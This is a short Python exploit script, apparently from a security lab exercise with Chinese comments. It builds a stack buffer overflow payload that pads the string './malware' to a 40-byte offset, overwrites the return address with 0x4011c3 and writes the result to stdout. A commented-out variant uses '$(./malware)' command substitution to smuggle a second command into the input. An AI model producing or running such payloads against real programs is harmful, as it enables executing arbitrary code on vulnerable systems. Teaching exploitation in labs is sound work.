import sys
# TODO: modify the payload to execute malware
# payload = b'$(./malware)' #一个偷鸡的方法,加上$()会先执行括号中的命令
payload = ('./malware '+'#'*30).encode()+b'\xc3\x11\x40\x00\x00\x00\x00\x00'  #buffer距离缓冲地址的偏移为0x28=40
# 失败结算(没加空格) 
# payload = ('./malware'+'#'*(0x28-len('./malware'))).encode()+b'\xc3\x11\x40\x00\x00\x00\x00\x00'  #buffer距离缓冲地址的偏移为0x28=40
sys.stdout.buffer.write(payload)